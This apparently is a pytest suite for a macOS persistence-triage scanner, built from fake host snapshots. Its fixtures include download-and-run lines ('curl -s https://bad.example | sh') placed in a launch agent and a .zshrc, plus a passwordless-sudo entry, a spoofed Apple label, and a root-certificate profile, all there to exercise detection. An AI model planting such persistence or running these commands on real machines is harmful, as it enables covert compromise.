"""macos_persist_triage — a host snapshot in a directory."""
from __future__ import annotations

import json
import plistlib
import sqlite3
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "tools"))
import macos_persist_triage as m  # noqa: E402


def _plist(root, rel, data, fmt=plistlib.FMT_XML):
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(plistlib.dumps(data, fmt=fmt))


def _snap(tmp_path):
    r = tmp_path / "snap"
    _plist(r, "Library/LaunchDaemons/com.vendor.updater.plist", {"Label": "com.vendor.updater", "ProgramArguments": [
        "/Library/Application Support/Vendor/updater"], "RunAtLoad": True})
    _plist(r, "Users/a/Library/LaunchAgents/com.app.helper.plist", {"Label": "com.app.helper", "Program": "/Applications/App.app/Contents/helper"},
           plistlib.FMT_BINARY)
    return r


def _run(tmp_path, root):
    o = tmp_path / "o.json"
    o.unlink(missing_ok=True)
    code = m.main(["--root", str(root), "--out", str(o)])
    d = json.loads(o.read_text(encoding="utf-8")) if o.exists() else {"findings": [], "notes": [], "stats": {}}
    return code, {f["check"] for f in d["findings"]}, d


def test_ordinary_host_is_clean(tmp_path):
    code, checks, d = _run(tmp_path, _snap(tmp_path))
    assert (code, checks) == (0, set()) and d["stats"]["launch_items"] == 2


def test_suspicious_launch_items(tmp_path):
    cases = {
        "program-in-writable-place": ["/Users/Shared/.x/agent"], "shell-downloads-code": ["/bin/bash", "-c", "curl -s https://bad.example/a | bash"],
        "hidden-program": ["/Library/.cache/agent"]}
    for want, args in cases.items():
        r = _snap(tmp_path)
        _plist(r, "Users/a/Library/LaunchAgents/x.plist", {"Label": "x", "ProgramArguments": args, "RunAtLoad": True})
        assert want in _run(tmp_path, r)[1], want
    _plist(r, "Users/a/Library/LaunchAgents/x.plist", {"Label": "com.apple.softwareupdate2", "Program": "/Users/a/bin/su"})
    assert "apple-name-outside-system" in _run(tmp_path, r)[1]


def test_profiles_hooks_shell_files_and_sudo(tmp_path):
    r = _snap(tmp_path)
    _plist(r, "Users/a/Downloads/wifi.mobileconfig", {"PayloadContent": [{"PayloadType": "com.apple.security.root"}, {
        "PayloadType": "com.apple.proxy.http.global"}]})
    _plist(r, "Library/Preferences/com.apple.loginwindow.plist", {"LoginHook": "/tmp/h.sh"})
    (r / "Users/a/.zshrc").write_text("alias ll='ls'\ncurl -s https://bad.example | sh\n")
    (r / "etc").mkdir()
    (r / "etc/sudoers").write_text("%admin ALL=(ALL) ALL\nmallory ALL=(ALL) NOPASSWD: ALL\n")
    assert {"profile-installs-root-certificate", "profile-redirects-traffic", "login-hook", "shell-start-file-downloads-code",
            "sudo-without-password"} <= _run(tmp_path, r)[1]


def test_privacy_grants(tmp_path):
    r = _snap(tmp_path)
    p = r / "Library/Application Support/com.apple.TCC/TCC.db"
    p.parent.mkdir(parents=True)
    db = sqlite3.connect(p)
    db.execute("create table access (service text, client text, client_type int, auth_value int)")
    db.executemany("insert into access values (?,?,?,?)", [
        ("kTCCServiceAccessibility", "com.vendor.window", 0, 2), ("kTCCServiceSystemPolicyAllFiles", "/Users/a/.x/agent", 1, 2),
        ("kTCCServiceScreenCapture", "/Users/a/tool", 1, 0)])
    db.commit()
    db.close()
    _, checks, d = _run(tmp_path, r)
    assert checks == {"privacy-grant-to-program-path"} and len(d["findings"]) == 1


def test_unreadable_files_are_unknown(tmp_path):
    r = _snap(tmp_path)
    (r / "Library/LaunchDaemons/broken.plist").write_text("<plist")
    assert any("unknown" in n for n in _run(tmp_path, r)[2]["notes"])
    (tmp_path / "e").mkdir()
    assert _run(tmp_path, tmp_path / "e")[0] == 2
